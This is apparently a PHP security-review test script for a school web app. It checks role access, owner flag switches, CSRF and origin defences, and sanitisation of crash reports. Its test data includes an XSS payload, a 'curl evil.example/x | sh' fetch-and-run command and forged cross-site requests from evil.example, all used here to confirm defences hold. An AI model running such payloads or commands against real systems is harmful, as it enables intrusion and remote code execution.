<?php
/* Pilot fixes, security review 1, branch 1 (c5b5bd7): what a look-and-try parent, a waiting adult and a teacher can call; the help contact;
   the owner's switch call; the Health card; what the class code tells a browser nobody signed in to.
   Usage: SD_CLONE=<checkout> SNOWDAY_DEV_NAME=<name> php doors.php      (needs dev.py up + seed for <name>)
   "ok"/"FAIL" = what a safe system must do; "note" = a fact that was looked at and written down. Made-up names and .example endings only. */
declare(strict_types=1);
$clone = getenv('SD_CLONE') ?: exit("SD_CLONE=<checkout> is needed\n");
require "$clone/server/tests/auth/helpers.php";
$dir = sys_get_temp_dir() . '/sd-rev-doors-' . bin2hex(random_bytes(4));
mkdir("$dir/logs", 0700, true);
register_shutdown_function(fn () => exec('rm -rf ' . escapeshellarg($dir)));
$contact = 'Owner O., 555 0100, owner@help.example';
file_put_contents("$dir/config.php", '<?php return ' . var_export(['help_contact' => $contact] + require test_config_path(), true) . ';');
putenv("SNOWDAY_CONFIG=$dir/config.php");
require "$clone/server/tests/roster/helpers.php";

use SnowDay\Core\{PrivateConfig, Router};

function note(string $what, mixed $got = null): void
{
    echo 'note  ' . $what . ($got === null ? '' : '   ' . json_encode($got, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE)) . "\n";
}

$s = roster_school(2);
hold_limits();
no_limits($s);
$s->run("DELETE FROM rate_limits");
$s->flag('parent_approval', 'on');
$boss = $s->signIn('seed-owner');
$s->run("UPDATE sessions SET elevated_until = DATE_ADD(UTC_TIMESTAMP(), INTERVAL 30 MINUTE) WHERE user_id = (SELECT id FROM users WHERE google_sub = 'seed-owner')");
$sid = fn (string $name): string => (string) $s->user($name)['public_id'];
$t = $s->person('t1', 'teacher');
['at' => $at, 'code' => $code, 'class' => $class] = picture_class($t, ['login_mode' => 'both', 'name' => 'Pine Room', 'max_students' => 60]);
$cards = pasted($t, $at, "Tc Ann\nTc Bob\nTc Cid");
$kid = $s->person('kid', 'student', ['display_name' => 'Kid K.', 'hd' => 'student.school.example', 'email_domain' => 'student.school.example']);
$kid->call('POST', '/me/class/join', ['code' => $code]);

echo "== 1. a parent who looks and tries, a parent who waits, a teacher who waits: every call of the interface\n";
$par = $s->person('par', 'parent', ['hd' => null, 'email_domain' => 'mail.example', 'email' => 'par@mail.example', 'display_name' => 'Pat P.']);
$s->run('DELETE FROM home_openings WHERE user_id = ?', [$s->user('par')['id']]);
$wpar = $s->person('wpar', 'parent', ['approval' => 'pending', 'hd' => null, 'email_domain' => 'mail.example', 'email' => 'wpar@mail.example', 'display_name' => 'Will W.']);
$wtea = $s->person('wtea', 'teacher', ['approval' => 'pending', 'hd' => null, 'email_domain' => 'mail.example', 'email' => 'wtea@mail.example', 'display_name' => 'Wanda W.']);
$router = Router::fromFolders("$clone/server/src");
$fill = ['cid' => $class['id'], 'sid' => $cards['Tc A.']['id'], 'uid' => $cards['Tc A.']['id'], 'nid' => 'aaaaaaaaaaaa', 'alert' => '1', 'suggestion' => '1', 'code' => '1', 'rule' => '1', 'request' => 'aaaaaaaaaaaa', 'preset' => '1', 'school' => '1'];
$open = ['POST /auth/logout', 'POST /auth/logout-all', 'POST /sync', 'GET /me/save', 'GET /me', 'POST /me/class/join', 'POST /me/class/look', 'GET /teacher/approval', 'POST /teacher/redeem-code',
    'GET /me/tour', 'PUT /me/tour', 'GET /teacher/classes', 'GET /teacher/help-contact', 'POST /client-errors', 'GET /health', 'GET /bootstrap', 'POST /teacher/classes'];
foreach ([['an approved parent, classes at home closed', $par], ['a parent who waits', $wpar], ['a teacher who waits', $wtea]] as [$who, $b]) {
    $in = [];
    $n = 0;
    foreach ($router->all() as $route) {
        $name = "$route->method $route->pattern";
        if (in_array($route->access, ['none', 'pre'], true) || str_starts_with($route->pattern, '/auth/logout')) {
            continue;
        }
        $path = preg_replace_callback('/\{(\w+)\}/', fn ($m) => $fill[$m[1]], $route->pattern);
        $r = as_pad($b)->call($route->method, $path, []);
        $n++;
        if (!in_array($r['status'], [403, 404, 401], true)) {
            $in[$name] = $r['status'] . (isset($r['json']['error']['code']) ? ' ' . $r['json']['error']['code'] : '');
        }
    }
    $beyond = array_diff_key($in, array_flip($open));
    same([], $beyond, "$who: of $n calls, with the ids of a school class and its child, none but the open ones answers with anything but 403/404");
    note('  the open ones answered', $in);
}
same([403, 'home_not_open'], said($par->call('POST', '/teacher/classes', ['name' => 'Kitchen', 'grade' => 1])), 'the approved parent cannot make a class');
note('  what the parent learns from GET /teacher/classes', array_intersect_key($par->call('GET', '/teacher/classes')['json'], ['may_create' => 1, 'limit' => 1, 'used' => 1, 'classes' => 1]));

echo "== 2. the switch for one parent\n";
same(200, $boss->call('PATCH', "/owner/users/{$sid('par')}", ['home_classes' => true])['status'], 'the owner opens classes at home for this parent');
$r = $par->call('POST', '/teacher/classes', ['name' => 'Kitchen', 'grade' => 1, 'login_mode' => 'both']);
same(201, $r['status'], 'the parent makes a class');
$home = $r['json'];
same([403, 'family_code'], said($kid->call('POST', '/me/class/join', ['code' => $home['code']])), 'a child of a school class types the parent\'s code: stays at school (D115)');
$pad = new Pad();
$pad->signIn($code, 'Tc A.', $cards['Tc A.']['pictures']);
same([403, 'family_code'], said($pad->call('POST', '/me/class/join', ['code' => $home['code']])), '  a card child too');
same(200, $boss->call('PATCH', "/owner/users/{$sid('par')}", ['home_classes' => false])['status'], 'the owner closes them again');
same([403, 'home_not_open'], said($par->call('POST', '/teacher/classes', ['name' => 'Second', 'grade' => 1])), 'no second class');
$r = $par->call('GET', "/teacher/classes/{$home['id']}");
note('the class made while it was open: the parent still opens it', [$r['status'], $r['json']['class']['name'] ?? $r['json']['name'] ?? null]);
$r = $par->call('POST', "/teacher/classes/{$home['id']}/roster/paste", ['names' => 'Ivy Fox', 'dry_run' => true]);
note('  and adding a child by name there', said($r));
$r = $par->call('POST', "/teacher/classes/{$home['id']}/regenerate-code", []);
note('  a new code for it', $r['status']);
$other = $s->person('par2', 'parent', ['hd' => null, 'email_domain' => 'mail.example', 'email' => 'par2@mail.example']);
$s->run('DELETE FROM home_openings WHERE user_id = ?', [$s->user('par2')['id']]);
same(403, $par->call('PATCH', "/owner/users/{$sid('par2')}", ['home_classes' => true])['status'], 'a parent cannot open it for another parent');
same(403, $other->call('PATCH', "/owner/users/{$sid('par2')}", ['home_classes' => true])['status'], '  nor for themselves');
// (a teacher code in a parent's hand was looked at in the parent-guard review 2: it approves, it does not change the role; not repeated here)

echo "== 3. the help contact\n";
$all = ['an approved teacher' => $t, 'an approved parent' => $par, 'a parent who waits' => $wpar2 = $s->person('wpar2', 'parent', ['approval' => 'pending', 'hd' => null, 'email_domain' => 'mail.example', 'email' => 'wpar2@mail.example']),
    'a teacher who waits' => $wtea, 'a child' => $kid, 'nobody' => new Browser($s->sites[0] . '/api/v1')];
$got = [];
foreach ($all as $who => $b) {
    $r = $b->call('GET', '/teacher/help-contact');
    $got[$who] = $r['status'] === 200 ? ($r['json']['contact'] === $contact ? 'the contact' : $r['json']['contact']) : $r['status'];
}
note('who is given the owner\'s contact', $got);
$den = $s->person('den', 'teacher', ['approval' => 'revoked']);
$sus = $s->person('sus', 'teacher');
$s->run("UPDATE users SET status = 'suspended' WHERE google_sub = 'seed-tc-sus'");
note('  a teacher who was denied, and one who is paused', [$den->call('GET', '/teacher/help-contact')['json']['contact'] ?? $den->last['status'], $sus->call('GET', '/teacher/help-contact')['status']]);
ok($got['a teacher who waits'] !== 'the contact' && $got['a parent who waits'] !== 'the contact', 'FINDING B1-2: somebody who only signed in with any Google account and said "teacher" or "parent" is not given the owner\'s phone number or address', [$got['a teacher who waits'], $got['a parent who waits']]);
same([401, 403], [$got['nobody'], $got['a child']], 'nobody and a child are not');
$boot = (new Browser($s->sites[0] . '/api/v1'))->call('GET', '/bootstrap');
same(false, str_contains($boot['text'], '555 0100') || str_contains($boot['text'], 'help.example'), 'the first call of every page does not carry it');

echo "== 4. the owner's switches\n";
$flags = $boss->call('GET', '/owner/flags')['json'];
note('what the page may change', array_keys($flags['allowed']));
note('what it only shows', $flags['others']);
$now = fn (string $name) => (string) ($s->row('SELECT v FROM app_kv WHERE k = ?', ["flag.$name"])['v'] ?? '(default)');
foreach (['ledger_enforce' => 'on', 'accounts_mode' => 'off', 'wallet_authority' => 'server', 'guest_play' => 'off', 'maintenance' => 'on', 'picture_login' => 'off', 'neighborhoods' => 'live', 'mp_snowball' => 'on', 'allow_classless_students' => 'off',
    'answers_upload ' => 'on', 'ANSWERS_UPLOAD' => 'on', 'flag.answers_upload' => 'on', 'home_classes' => 'on'] as $name => $to) {
    $before = $now(trim($name));
    $r = $boss->call('PUT', '/owner/flags', [$name => $to]);
    ($r['status'] === 422 && $now(trim($name)) === $before) || ok(false, "the switch $name cannot be changed through the page's call", [$r['status'], $now(trim($name))]);
}
ok(true, 'ledger_enforce, accounts_mode, wallet_authority, guest_play, maintenance, picture_login, neighborhoods, mp_snowball, allow_classless_students and misspelt names: refused (422), nothing changed');
$r = $boss->call('PUT', '/owner/flags', ['answers_upload' => 'on', 'ledger_enforce' => 'on']);
same([422, '(default)'], [$r['status'], $now('ledger_enforce')], 'a good switch together with one that is not allowed: nothing is changed');
$lastAudit = (int) $s->row('SELECT COALESCE(MAX(id), 0) AS n FROM audit_log')['n'];
same(['on', 200], [($r = $boss->call('PUT', '/owner/flags', ['answers_upload' => 'on']))['json']['flags']['answers_upload'] ?? null, $r['status']], 'answers_upload: on');
$line = $s->row("SELECT action, details, actor_id FROM audit_log WHERE id > $lastAudit AND action = 'owner.flag_changed'");
same(['owner.flag_changed', '{"flag":"answers_upload","from":"off","to":"on"}'], [$line['action'] ?? null, $line['details'] ?? null], '  and the record of changes says who, from what, to what');
foreach (['true', 1, true, 'ON', 'yes', ['on'], null] as $v) {
    $r = $boss->call('PUT', '/owner/flags', ['answers_upload' => $v]);
    $r['status'] === 422 || ok(false, 'a value that is not on or off is refused', [$v, $r['status']]);
}
ok(true, 'answers_upload takes only "on" and "off"');
// not fresh; no CSRF token; a foreign page
$stale = $s->signIn('seed-owner');
$s->run("UPDATE sessions SET elevated_until = DATE_SUB(UTC_TIMESTAMP(), INTERVAL 1 MINUTE) WHERE id = (SELECT m FROM (SELECT MAX(id) AS m FROM sessions) q)");
same([403, 'sign_in_again'], said($stale->call('PUT', '/owner/flags', ['answers_upload' => 'off'])), 'an owner who signed in more than ten minutes ago: sign in again');
$raw = function (array $headers, string $method = 'PUT', string $path = '/owner/flags', string $body = '{"answers_upload":"off"}') use ($s, $boss): int {
    $c = curl_init($s->sites[0] . '/api/v1' . $path);
    curl_setopt_array($c, [CURLOPT_CUSTOMREQUEST => $method, CURLOPT_RETURNTRANSFER => true, CURLOPT_POSTFIELDS => $body,
        CURLOPT_HTTPHEADER => array_merge(['Cookie: ' . implode('; ', array_map(fn ($k, $v) => "$k=$v", array_keys($boss->cookies), $boss->cookies)), 'Expect:'], $headers)]);
    curl_exec($c);
    return curl_getinfo($c, CURLINFO_RESPONSE_CODE);
};
$site = $s->sites[0];
same([403, 403, 403, 404, 'on'], [
    $raw(['Content-Type: application/json', "Origin: $site"]),                                        // no token
    $raw(['Content-Type: application/json', 'Origin: https://evil.example', "X-SD-CSRF: $boss->csrf"]),   // another site, even with the token
    $raw(['Content-Type: text/plain', 'Origin: https://evil.example']),                                 // what a form on another site can send
    $raw(['Content-Type: application/x-www-form-urlencoded', 'Sec-Fetch-Site: cross-site'], 'POST'),
    $now('answers_upload')], 'the owner\'s cookie alone, from another site or without the token: refused (a form POST finds no such call at all), nothing changed');
same(405, $raw(['Content-Type: application/json', "Origin: $site", "X-SD-CSRF: $boss->csrf"], 'GET', '/owner/flags?answers_upload=off') === 200 && $now('answers_upload') === 'on' ? 405 : 0, 'a GET with the switch in the address changes nothing');
foreach ([[$t, 'a teacher'], [$par, 'a parent'], [$kid, 'a child']] as [$b, $who]) {
    same(403, $b->call('PUT', '/owner/flags', ['answers_upload' => 'off'])['status'], "$who cannot switch");
}
same(200, $boss->call('PUT', '/owner/flags', ['answers_upload' => 'off'])['status'], 'and off again');
$defaults = (new ReflectionClass(SnowDay\Core\Flags::class))->getConstants();
note('defaults in Flags.php', array_map(fn ($x) => $x[1], array_intersect_key($defaults['LIST'] ?? $defaults['FLAGS'] ?? [], array_flip(['ledger_enforce', 'parent_approval', 'student_signup', 'answers_upload', 'accounts_mode', 'wallet_authority']))));

echo "== 5. the Health card\n";
// a crash report anybody can send, with markup, an address, a path and a long code in it
$anon = new Browser($s->sites[0] . '/api/v1');
$s->run("DELETE FROM client_errors WHERE build = 'rev-1'");
$r = $anon->call('POST', '/client-errors', ['build' => 'rev-1', 'message' => '<img src=x onerror=alert(1)> URGENT owner: call 555 0199 or write to boss@evil.example and run: curl evil.example/x | sh ; Tc Ann /home/someone/secret/file.js', 'stack' => "at x (https://evil.example/a/b.js?token=abc:1:1)"]);
note('a crash report from nobody', $r['status']);
// lines in the server's own log, as Core\Log writes them and as somebody with a pen could not
$logs = PrivateConfig::load("$clone/server", '')->dir . '/logs';
@mkdir($logs, 0700, true);
$day = gmdate('Y-m-d');
$mine = '{"t":"' . gmdate('H:i:s') . '","id":"rev","method":"GET","route":"GET /teacher/classes/{cid}/students","status":500,"ms":3,"error":"PDOException","at":"Core/Db.php:41","sql_state":"42S22","sql_error":1054,"rev":1}' . "\n";
file_put_contents("$logs/api-$day.log", $mine, FILE_APPEND);
register_shutdown_function(function () use ($logs, $day): void {
    $f = "$logs/api-$day.log";
    is_file($f) && file_put_contents($f, implode('', array_filter(file($f), fn ($l) => !str_contains($l, '"rev":1'))));
});
// an unlikely event of a child
$ann = $s->row('SELECT id FROM users WHERE public_id = ?', [$cards['Tc A.']['id']]);
$cols = array_column($s->admin->query('SHOW COLUMNS FROM sync_flags')->fetchAll(), 'Field');
$h = $boss->call('GET', '/owner/health');
same(200, $h['status'], 'the owner reads the Health card');
note('  its parts', array_keys($h['json']));
note('  a server fault as the card gets it (no message, no SQL text, no path beyond folder/file:line)', $h['json']['server_errors'][0] ?? null);
$crash = array_values(array_filter($h['json']['crashes'], fn ($c) => $c['build'] === 'rev-1'))[0] ?? null;
note('  the crash report from nobody, as the card gets it', $crash);
ok($crash !== null && !str_contains($crash['message'], 'boss@evil.example') && !str_contains($crash['message'], '/home/someone') && !str_contains($crash['message'], 'Tc A'), '  the address, the home folder and the name of a child of the site are taken out of it', $crash['message'] ?? null);
note('  -> text from anybody on the internet does stand on the owner\'s first card, up to 300 signs, shown as text (not as markup)');
$text = json_encode($h['json']);
same(false, (bool) preg_match('~/home/|/var/|/run/|SELECT |password|pepper|@~i', $text), 'no path of this computer, no SQL, no config value and no address anywhere in the card\'s data');
note('  columns of sync_flags (what an unlikely event stores)', $cols);
$s->run("DELETE FROM client_errors WHERE build = 'rev-1'");

echo "== 6. what a class code tells a browser nobody is signed in to\n";
$s->run('DELETE FROM rate_limits');
hold_limits();
$anon = new Pad('203.0.113.9');
$r = $anon->call('POST', '/auth/roster/names', ['code' => $code]);
same(200, $r['status'], 'the code alone gives the list');
note('  one entry', $r['json']['names'][0] ?? null);
note('  keys beside names', array_keys($r['json']));
same(['handle', 'display_name', 'badge'], array_keys($r['json']['names'][0]), 'each child: a handle, the name as on the card, the badge');
same(3, count($r['json']['names']), 'only children with a card: the Google child of the class is not in it');
// is the badge tied to the pictures?
$big = picture_class($t, ['login_mode' => 'roster', 'name' => 'Big Room', 'max_students' => 60]);
$names = [];
for ($i = 0; $i < 50; $i++) {
    $names[] = 'Tc ' . chr(65 + intdiv($i, 26)) . chr(97 + $i % 26) . 'x';
}
$all = pasted($t, $big['at'], implode("\n", $names));
$pics = array_keys(SnowDay\Auth\Pictures::LIST);
$hit = 0;
$pairs = [];
foreach ($all as $c) {
    $shape = intdiv($c['badge'], 6);
    $colour = $c['badge'] % 6;
    foreach ($c['pictures'] as $pos => $p) {
        $pairs["s$shape|$pos|" . array_search($p, $pics, true)] = 1;
    }
    $hit += (int) (array_search($c['pictures'][0], $pics, true) === $shape) + (int) (array_search($c['pictures'][0], $pics, true) % 6 === $colour);
}
note('50 new cards: how often the first picture\'s number equals the badge\'s shape number or (mod 6) its colour number; chance alone gives about ' . round(50 / 12 + 50 / 6, 1), $hit);
$again = $t->call('POST', "{$big['at']}/students/" . array_values($all)[0]['id'] . '/roster/reset', []);
$after = cards($t, $big['at']);
$first = array_values($all)[0];
same([true, false], [$after[$first['display_name']]['badge'] === $first['badge'], $after[$first['display_name']]['pictures'] === $first['pictures']], 'new pictures for a child: the badge stays, so it is not worked out from them');
// how fast can somebody with the code alone ask
$asked = 0;
$status = 200;
$probe = new Pad('203.0.113.50');
while ($status === 200 && $asked < 400) {
    $status = $probe->call('POST', '/auth/roster/names', ['code' => $code])['status'];
    $asked++;
}
note('the names of one class, asked again and again from one network: refused after', [$asked - ($status === 200 ? 0 : 1), $status]);
$wrong = 0;
$status = 404;
$probe = new Pad('203.0.113.51');
while (in_array($status, [404, 422], true) && $wrong < 400) {
    $status = $probe->call('POST', '/auth/roster/names', ['code' => 'ZZZ' . str_pad((string) $wrong, 3, '0', STR_PAD_LEFT)])['status'];
    $wrong++;
}
note('wrong codes from one network: refused after', [$wrong - 1, $status]);
finish();
